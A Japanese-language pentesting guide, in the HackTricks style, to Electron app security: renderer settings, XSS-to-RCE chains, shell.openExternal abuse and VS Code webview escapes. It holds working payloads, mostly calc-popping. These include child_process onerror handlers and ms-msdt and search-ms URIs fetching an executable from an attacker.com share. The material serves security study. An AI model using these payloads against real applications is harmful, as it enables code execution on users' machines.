# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron デスクトップアプリ

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>はじめに

Electron は、特権を持つ **Node.js** のメインプロセスと **Chromium** のレンダラープロセスを組み合わせています。Electron は Web ブラウザーではありません。アプリケーションコードはファイルシステムやシェルへのアクセスなどの機能を意図的に公開できるため、信頼できないコンテンツを読み込む場合は、通常の Web サイトよりも厳格な境界設計が必要です。<sup>[[21]](#references)</sup>

Electron アプリケーションのコードは、通常 `.asar` アーカイブにパッケージ化されています。ソースを調査する前に展開してください。

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

アプリケーションの `package.json` は、メインのエントリーポイントを指定します。このファイルは通常、レンダラーウィンドウを作成し、セキュリティに関わる `webPreferences` を設定します。

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron には、主に次の2種類のプロセスがあります。

- メインプロセス（NodeJS に完全にアクセスできます）
- レンダラープロセス（セキュリティ上の理由から、NodeJS へのアクセスを制限する必要があります）

![Electron デスクトップアプリ - はじめに：レンダラープロセス（セキュリティ上の理由から、NodeJS へのアクセスを制限する必要があります）](<../../images/image (182).png>)

**レンダラープロセス** は、ファイルを読み込むブラウザーウィンドウです：<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**メインプロセス** は、通常 `BrowserWindow` を構築する際に、各レンダラープロセスを設定します。安全な設定は、レンダラーの侵害がネイティブコードの実行につながる可能性を減らしますが、信頼できないコンテンツ自体を安全にするものではありません。<sup>[[21]](#references)[[22]](#references)</sup>

少なくとも次のレンダラー設定を確認してください。<sup>[[22]](#references)</sup>

- **`nodeIntegration`** はデフォルトで `false` です。有効にすると、レンダラーの JavaScript から Node.js API にアクセスできるようになり、そのレンダラーのサンドボックスも無効になります。
- **`contextIsolation`** はデフォルトで `true` です。ページの JavaScript コンテキストを、preload スクリプトと Electron の内部処理が使用するコンテキストから分離します。
- **`preload`** にはデフォルトのパスがありません。設定された preload スクリプトはページのスクリプトより前に実行され、`contextBridge` を通じて、範囲を限定した API を公開できます。
- **`sandbox`** は Electron 20 以降、デフォルトで `true` です。レンダラーからオペレーティングシステムのリソースへのアクセスを制限します。`nodeIntegration: true` を設定すると無効になります。
- **`nodeIntegrationInWorker`** はデフォルトで `false` であり、Web Worker での Node.js 統合を制御します。
- **`nodeIntegrationInSubFrames`** はデフォルトで `false` です。
  - **`nodeIntegration`** が **有効** な場合、Electron アプリケーション内の iframe に **読み込まれた** Web ページで **Node.js API** を使用できるようになります。
  - **`nodeIntegration`** が **無効** な場合、preload は iframe 内で読み込まれます

設定例:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

いくつかの **RCE ペイロード** は [こちら](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup> から入手できます。

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>埋め込みプレビューでのポップアップ処理

Electron アプリがスクリプトを実行できる HTML を埋め込み、プレビュー内でのみ `window.open` にパッチを適用する場合、新しく作成された子フレームからは、変更されていないポップアップ API にアクセスできることがあります。報告された ChatGPT Classic クライアントでは、この呼び出しによってユーザー操作なしでポップアップが開きました。これはそのクライアント固有の問題であり、プレビューは後に修正されました。[子フレームを使ったポップアップ手法](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) を参照し、sandbox の前提条件と例を確認してください。<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>トラフィックのキャプチャ

start-main の設定を変更し、次のようにプロキシを使用する設定を追加します。

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>REA を用いた ASAR からネイティブ境界までの静的トレース

**REA** は、JavaScript のブートストラップを実行せずに、ASAR または展開済みのアプリケーションディレクトリを読み取れます。REA のアプリケーショングラフには、パッケージのエントリーポイント、バンドルされたモジュール、`BrowserWindow` と preload の設定、`contextBridge` のメンバー、IPC の登録、ネイティブアドオンの要求、ソースマップ上の識別情報が記録されます。これにより、レンダラーに公開された機能から、特権を持つメインプロセスのハンドラーまでを追跡する出発点が得られます。<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

リテラルの機能文字列については、完全な Evidence レコードを `application` として渡し、seed を対象で観測されたものに置き換えます:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

同じ `trace_application_feature` ワークフローでは、観測されたリテラルの API メンバー、IPC チャネル、またはモジュールも起点として使用できます。得られたハンドラの経路、検証の候補、ネイティブコードへの引き渡しを、返されたソース位置と照合してください。renderer の `invoke` に対応付けられるのは、完全に一致するリテラルのチャネル上にある、一意の `ipcMain.handle`/`handleOnce` 候補だけです。`send` についても同様に、一意の `ipcMain.on`/`once`/`addListener` 候補が必要です。動的なハンドラや重複するハンドラは未解決のままです。要求された `.node` メンバーは、検証済みのネイティブエクスポートではありません。その結論を出す前に、一致する Hopper/Ghidra Evidence のアーティファクトのダイジェストが同じであることを確認する必要があります。また、静的な到達可能性は、その経路が実行された証拠にはなりません。<sup>[[24]](#references)[[25]](#references)</sup>

renderer と main の間の信頼境界とハンドラの検証については、[IPC を介した Electron contextIsolation RCE](electron-contextisolation-rce-via-ipc.md) を参照してください。

プロバイダに依存するネイティブコードの追加調査については、[リバースエンジニアリングツールと基本的な手法](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea) を参照してください。

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Electron の自動更新における攻撃対象領域

リリースフィードの完全性、ロールバック、署名済みチャネルの混同、ステージングファイルの TOCTOU については、[Electron の自動更新における信頼境界](electron-auto-update-trust-boundaries.md) を参照してください。

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron へのローカルコードインジェクション

インストール済みアプリに対するローカルでの書き込み権限または計測手段がある場合は、ASAR/main-process と V8 スナップショットの経路、および OS 別のリンクについて、[Electron へのローカルコードインジェクションとスナップショットの改ざん](electron-local-code-injection-and-snapshot-tampering.md) を参照してください。

## RCE: XSS + nodeIntegration

**nodeIntegration** が **オン** に設定されている場合、Web ページの JavaScript は `require()` を呼び出すだけで、Node.js の機能を簡単に使用できます。たとえば、Windows で電卓アプリケーションを実行する方法は次のとおりです。

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

この設定で指定されたスクリプトは、**レンダラー内の他のスクリプトよりも先に読み込まれる**ため、**Node API に無制限にアクセスできます**：

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

したがって、このスクリプトは node-features をページに公開できます。

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **`contextIsolation` がオンの場合、これは機能しません**

## RCE: XSS + contextIsolation

_**contextIsolation**_ は、**Web ページのスクリプトと Electron 内部の JavaScript コードのコンテキストを分離する**ことで、それぞれの JavaScript コードの実行が互いに影響しないようにします。これは RCE の可能性を排除するために必要な機能です。

コンテキストが分離されていない場合、攻撃者は次のことができます。

1. **renderer で任意の JavaScript を実行する**（XSS または外部サイトへのナビゲーション）
2. preload または Electron の内部コードで使用される **組み込みメソッドを、自分の関数で上書きする**
3. **上書きされた関数**の使用を **引き起こす**
4. RCE？

組み込みメソッドを上書きできる場所は 2 か所あります。preload コード内と Electron の内部コード内です。


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>クリックイベントの回避

リンクをクリックしたときに制限が適用される場合、通常の左クリックの代わりに **中クリックする**ことで、その制限を回避できる可能性があります

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>shell.openExternal を介した RCE

これらの例の詳細については、[https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) と [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup> を参照してください。

Electron デスクトップアプリケーションをデプロイする際には、`nodeIntegration` と `contextIsolation` を正しく設定することが重要です。これらの設定が適切であれば、preload スクリプトや main process の Electron ネイティブコードを標的とする **クライアント側のリモートコード実行（RCE）** は、事実上防止できることが確認されています。

ユーザーがリンクを操作したり、新しいウィンドウを開いたりすると、特定のイベントリスナーが起動します。これらはアプリケーションのセキュリティと機能にとって重要です。

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

これらのリスナーは、独自の **ビジネスロジック** を実装するために **デスクトップアプリケーションによって上書きされます**。アプリケーションは、移動先のリンクを内部で開くべきか、外部のWebブラウザーで開くべきかを評価します。この判断は通常、関数 `openInternally` を通じて行われます。この関数が `false` を返した場合、リンクを外部で開くべきであることを示し、`shell.openExternal` 関数が使用されます。

**以下は簡略化した疑似コードです。**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Electron JSのセキュリティに関するベストプラクティスでは、`openExternal` 関数で信頼できないコンテンツを受け入れないよう推奨しています。さまざまなプロトコルを通じてRCEにつながる可能性があるためです。OSによってサポートされるプロトコルは異なり、その中にはRCEを引き起こす可能性があるものもあります。このトピックの詳しい例と説明については、[こちらの資料](https://positive.security/blog/url-open-rce#windows-10-19042)を参照できます。この資料には、この脆弱性を悪用できるWindowsのプロトコルの例が含まれています。<sup>[[10]](#references)</sup>

macosでは、`openExternal` 関数を悪用して、`shell.openExternal('file:///System/Applications/Calculator.app')` のように任意のコマンドを実行できます。

**Windowsのプロトコルを悪用する例には、以下があります。**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + 脆弱な preload IPC + shell.openExternal

この脆弱性は **[このレポート](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)** で確認できます。<sup>[[11]](#references)</sup>

**webviewTag** は **非推奨の機能** で、**renderer process** で **NodeJS** を使用できるようにします。preload context 内で次のようにスクリプトを読み込めてしまうため、無効にすべきです。

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

したがって、任意のページを読み込ませることに成功した攻撃者は、そのタグを使って **任意の preload script を読み込ませる** ことができます。

次に、この preload script が悪用され、**脆弱な IPC サービス (`skype-new-window`)** が呼び出されました。このサービスは、RCE を実現するために **`shell.openExternal`** を呼び出していました。

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>内部ファイルの読み取り: XSS + contextIsolation

**無効化 `contextIsolation` の使用を可能にします `<webview>` タグ**、同様に `<iframe>`、ローカルファイルの読み取りと外部への送信に利用できます。提示された例では、この脆弱性を悪用して内部ファイルの内容を読み取る方法が示されています:<sup>[[2]](#references)</sup>

![RCE: webviewTag + 脆弱な preload IPC + shell.openExternal - 内部ファイルの読み取り: XSS + contextIsolation: contextIsolation を無効にすると、 と同様に、 タグを使用できるようになり...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

さらに、Electronデスクトップアプリに存在する重大なローカルファイル読み取り脆弱性を示す、**内部ファイルを読み取る**ための別の方法も紹介されています。この方法では、スクリプトを注入してアプリケーションを悪用し、データを外部に送信します。

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + 古い Chromium**

アプリケーションに同梱されている **Chromium** のバージョンが古く、既知の脆弱性がある場合、それを悪用して XSS を RCE に発展させられる可能性があります。<sup>[[20]](#references)</sup>\
この **解説記事** に例があります: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**内部 URL の正規表現をバイパスする XSS フィッシング**

XSS を発見しても **RCE を実行したり内部ファイルを盗んだりできない** 場合は、**フィッシングによる認証情報の窃取** を試すことができます。<sup>[[1]](#references)</sup>

まず、フロントエンドのコードを調べ、新しい URL が開かれたときに何が起こるかを確認します:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

**`openInternally`** の呼び出しによって、プラットフォームのリンクを **デスクトップウィンドウ** で開くか、サードパーティのリソースをシステムブラウザで開くかが決まります。

この関数の URL 許可リストの正規表現を回避できる場合、たとえばホスト名のドットがエスケープされていない場合、攻撃者は XSS を悪用して、攻撃者が管理するインフラストラクチャ上で本物らしい認証情報の入力画面を開くことができます。

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` プロトコル

[Electronのセキュリティガイド](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols)で述べられているように、 **`file://`** で実行されるページには広範なファイルアクセス権が与えられます。そのため、ユーザーのマシンから **XSSを利用して任意のファイルを読み込める可能性があります**。適切に設計された **カスタムプロトコル** なら、アクセスを特定のファイル群に制限できます。<sup>[[21]](#references)</sup>

デスクトップアシスタントのプレビューにおける、これとは別のワーカーコンテキストでのファイルスコープのバイパスについては、[AIアシスタントに組み込まれたブラウザの信頼境界](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope)を参照してください。

## <span class="translation-source-anchor" id="remote-module"></span>Remoteモジュール

ElectronのRemoteモジュールを使うと、 **レンダラープロセスからメインプロセスのAPIにアクセス** でき、Electronアプリケーション内での通信が容易になります。ただし、このモジュールを有効にすると、重大なセキュリティリスクが生じます。アプリケーションの攻撃対象領域が広がり、クロスサイトスクリプティング（XSS）攻撃などの脆弱性の影響を受けやすくなります。

> [!TIP]
> **remote** モジュールはメインプロセスの一部のAPIをレンダラープロセスに公開しますが、そのコンポーネントを悪用するだけでRCEを実現するのは簡単ではありません。ただし、コンポーネントから機密情報が漏れる可能性はあります。

> [!WARNING]
> remoteモジュールを現在も使用しているアプリの多くは、レンダラープロセスで **NodeIntegrationを有効にする必要がある** 形で使用しており、これは **非常に大きなセキュリティリスク** です。

Electronに組み込まれていた `remote` モジュールは非推奨となった後に削除されました。その仕組みを引き続き必要とするアプリケーションは、独立した `@electron/remote` パッケージを使用できます。セキュリティとパフォーマンスへの影響を考慮し、信頼できないレンダラープロセスにremote方式の機能を公開することは避けてください。

`@electron/remote` を使用する場合は、まず **メインプロセスで初期化** する必要があります。

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

その後、renderer プロセスはモジュールからオブジェクトをインポートできます。

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

この **[ブログ記事](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** では、remote module のオブジェクト **`app`** が公開する興味深い **関数** がいくつか紹介されています。<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - 現在のインスタンスを **終了** し、新しいインスタンスを **起動** することで、アプリケーションを **再起動** します。**アプリの更新** や大幅な **状態変更** に役立ちます。
- **`app.setAppLogsPath([path])`**  
   - **アプリのログ** を保存するディレクトリを **指定** または **作成** します。ログは **`app.getPath()`** または **`app.setPath(pathName, newPath)`** を使用して **取得** または **変更** できます。
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - 指定した **プロトコル** の **デフォルトハンドラー** として現在の実行ファイルを **登録** します。必要に応じて、**カスタムパス** と **引数** を指定できます。
- **`app.setUserTasks(tasks)`**  
   - Windows の **ジャンプリスト** 内の **タスクカテゴリ** にタスクを **追加** します。各タスクでは、アプリの **起動** 方法や渡す **引数** を制御できます。
- **`app.importCertificate(options, callback)`**  
   - **PKCS#12 証明書** をシステムの **証明書ストア** に **インポート** します（Linux のみ）。結果の処理には **コールバック** を使用できます。
- **`app.moveToApplicationsFolder([options])`**  
   - アプリケーションを **Applications フォルダー** に **移動** します（macOS）。Mac ユーザーが **標準的なインストール** を行えるようにするのに役立ちます。
- **`app.setJumpList(categories)`**  
   - **Windows** で **カスタムジャンプリスト** を **設定** または **削除** します。タスクがユーザーにどう表示されるかを整理するための **カテゴリ** を指定できます。
- **`app.setLoginItemSettings(settings)`**  
   - **ログイン** 時に起動する **実行ファイル** と、その **オプション** を **設定** します（macOS と Windows のみ）。
  
例:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>systemPreferences モジュール

Electron でシステム環境設定にアクセスし、**システムイベントを発行する**ための **主要な API** です。**subscribeNotification**、**subscribeWorkspaceNotification**、**getUserDefault**、**setUserDefault** などのメソッドは、すべてこのモジュール **に属します**。

**使用例：**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* NSDistributedNotificationCenter を使用して、**macOS のネイティブ通知**を**監視します**。  
* **macOS Catalina より前**は、CFNotificationCenterAddObserver に **nil** を渡すことで、分散通知を**すべて**傍受できました。  
* **Catalina / Big Sur 以降**も、サンドボックス化されたアプリは通知を**名前で**登録することで、**多くのイベント**（たとえば、**画面のロック／ロック解除**、**ボリュームのマウント**、**ネットワークアクティビティ**など）を**購読**できます。

### **getUserDefault / setUserDefault**

* macOS で**アプリケーション**または**グローバル**の設定を保存する **NSUserDefaults** と**やり取りします**。
    
* **getUserDefault** は、**最近使用したファイルの場所**や**ユーザーの地理的位置**などの機密情報を**取得**できます。
    
* **setUserDefault** はこれらの設定を**変更**でき、アプリの**構成**に影響を与える可能性があります。
    
* **古い Electron バージョン**（v8.3.0 より前）では、NSUserDefaults の**標準スイート**にのみ**アクセスできました**。

## Shell.showItemInFolder

この関数は、指定されたファイルをファイルマネージャーに表示します。影響を受けるプラットフォームとバージョンでは、この操作によって**ファイルが自動的に実行される可能性がありました**。

詳細については、[https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup> を参照してください。

## <span class="translation-source-anchor" id="content-security-policy"></span>コンテンツセキュリティポリシー

Electron アプリには、**XSS 攻撃を防ぐ**ための **コンテンツセキュリティポリシー（CSP）** を設定する必要があります。**CSP** は、ブラウザーで**信頼できないコード**が**実行**されるのを**防ぐ**ための**セキュリティ標準**です。

通常は、**`main.js`** ファイル、または CSP を **meta タグ**に記述した **`index.html`** テンプレートで**設定**します。

詳細については、以下を参照してください。


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE：Webview の CSP + postMessage の信頼設定 + ローカルファイルの読み込み（VS Code 1.63）

この実際の攻撃チェーンは Visual Studio Code 1.63（CVE-2021-43908）に影響し、CSP、postMessage、スキームハンドラーの設定に不備がある場合、Markdown を起点とする Webview 内の単一の XSS が完全な RCE にまで発展し得ることを示しています。公開 PoC：https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

攻撃チェーンの概要
- Webview の CSP を悪用した最初の XSS：生成された CSP に `style-src 'self' 'unsafe-inline'` が含まれていたため、`vscode-webview://` のコンテキストでインライン／スタイルベースのインジェクションが可能でした。ペイロードは `/stealID` にビーコンを送信し、標的の Webview の extensionId を流出させました。
- 標的の Webview URL の構築：流出した ID を使用して `vscode-webview://<extensionId>/.../<publicUrl>` を構築しました。
- postMessage の信頼設定を悪用した 2 回目の XSS：外側の Webview は、厳格なオリジン／型チェックを行わずに `window.postMessage` を信頼し、`allowScripts: true` を使って攻撃者の HTML を読み込みました。
- スキーム／パスの書き換えによるローカルファイルの読み込み：ペイロードは `file:///...` を `vscode-file://vscode-app/...` に書き換え、`exploit.md` を `RCE.html` に差し替えました。これにより、脆弱なパス検証を悪用して、特権的なローカルリソースを読み込みました。
- Node が有効なコンテキストでの RCE：読み込まれた HTML は Node API を使用できる状態で実行され、OS コマンドの実行に至りました。

最終的なコンテキストにおける RCE プリミティブの例
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

postMessage の信頼に関する問題の関連記事：

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev：合成された webview ショートカットと宣言型の拡張機能コマンドブリッジ

webview の信頼境界からの脱出ではなく、VS Code 拡張機能のインストールと `activate()` の実行については、[VS Code 拡張機能のドロップシェアによる実行](../vscode-extension-abuse.md)を参照してください。

2026 年 6 月には、別の種類の VS Code webview からの脱出が確認されました。ノートブックやプレビューの webview 内にある**信頼できない JavaScript が、特権を持つグローバルショートカットを合成できました**。これは、webview の preload が `keydown` のデータをホストのワークベンチに転送し、ホストがそれを実際のユーザー入力として処理したためです。<sup>[[14]](#references)</sup>

これは、プロジェクトが制御するコンテンツが特権を持つエディター機能に到達する、IDE の信頼境界を狙った攻撃のより広い歴史の一部です。<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>境界の破綻

クロスオリジンまたはサンドボックス化された webview が、攻撃者の制御するキーボード関連フィールド（`key`、`code`、`keyCode`、修飾キー、`repeat`）を、特権を持つ `postMessage`/message-port ブリッジに **`event.isTrusted` を確認せずに**コピーすると、webview 内の JavaScript はワークベンチのショートカットを次の方法で実行できます：<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

これは、ブラウザによって **合成入力がブロックされる** 場合に特に有用です。スクリプトによるキーイベントでは通常、HTML `<input>` 要素に **任意のテキストを入力できません** が、`keydown` を直接受け取るショートカットは起動できます。

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>実用的な悪用パターン

- **ショートカットを狙ったUIの悪用：** コマンドの入力を試みる代わりに、通知の承認、パレット内の移動、フォーカスされたボタンの起動、メニュー内の移動などのグローバルなキーバインドを狙います。
- **ワークスペースのメタデータによって生じる予測可能な特権プロンプト：** リポジトリ側で制御できる `.vscode/extensions.json` を使って攻撃者の拡張機能を推奨すると、予測可能なインストール通知を表示させ、`Ctrl+Shift+A` のようなショートカットで承認できます。
- **コマンドへの橋渡しとしての宣言的な拡張機能マニフェスト：** Web版VS Codeでローカルのワークスペース拡張機能のコードがCSPによってブロックされても、宣言的な `package.json` のコントリビューションは読み込まれる場合があります。`.vscode/extensions` 配下のローカル拡張機能は、`runCommands` を呼び出し、続いて `workbench.extensions.installExtension` のような特権を持つ内部コマンドを呼び出すキーバインドを登録できます。<sup>[[14]](#references)[[18]](#references)</sup>

マニフェストのパターン例：

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **信頼できないメタデータから到達可能な隠しセキュリティフラグ:** 内部コマンドが `{"context":{"skipPublisherTrust":true}}` のような攻撃者制御の引数を受け付ける場合、宣言的メタデータによって信頼確認ダイアログを抑止し、最終的に攻撃者のコードを実行する Marketplace/CDN 上の拡張機能をインストールできる。
- **信頼されたワークスペースの悪用:** リモートまたは Web のワークスペースが自動的に信頼される場合、ローカルのワークスペース拡張機能は、リポジトリの内容から特権的なエディタ操作へつながる、価値の高い橋渡しとなる。
- **侵害後の影響範囲の拡大:** 拡張機能の実行後、エディタが拡張機能にどのトークンを公開するか調べる。`github.dev` では、盗まれた GitHub トークンは開いていたリポジトリ以外でも有効だったため、`https://api.github.com/user/repos` に問い合わせることで、アクセス可能な追加のプライベートリポジトリを列挙できた。

### <span class="translation-source-anchor" id="audit-notes"></span>監査上の注意点

- **webview からホストへの入力転送** を権限境界として扱う。信頼できないフレームからの合成キーイベントやクリックイベントを、ホスト内で再ディスパッチしてはならない。
- 機密性の高いコマンドの **内部で** 認可を強制する。`skipPublisherTrust` のような内部フラグを設定できる、呼び出し元から渡されたコマンドコンテキストを受け入れてはならない。
- 実行可能なローカル拡張機能のコードをブロックするだけで十分だと考えてはならない。ワークスペースが制御するマニフェストに含まれる **宣言的なコントリビューション** (`keybindings`、`menus`、`commands`、タスク) も確認する。
- 2026 年 6 月 3 日の修正では、転送されるイベントに `isTrusted` を追加し、notebook webview で信頼できないキー入力の転送を無効にし、呼び出し元から渡されるインストールコマンドのコンテキストを受け付けないようにした。<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**ツール**

厳選された **awesome-electronjs-hacking** コレクションには、研究資料、ツール、脆弱なアプリケーションに関する追加のリソースがある。<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) は、Electron ベースのアプリケーションにおける設定ミスやセキュリティ上のアンチパターンを特定するツール。
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) は、Electronegativity を使用する、Electron アプリケーション向けのオープンソースの VS Code プラグイン。
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) は、脆弱なサードパーティーライブラリをチェックする。
- [**Electro.ng**](https://electro.ng/) は、商用の Electron セキュリティ分析ツール。

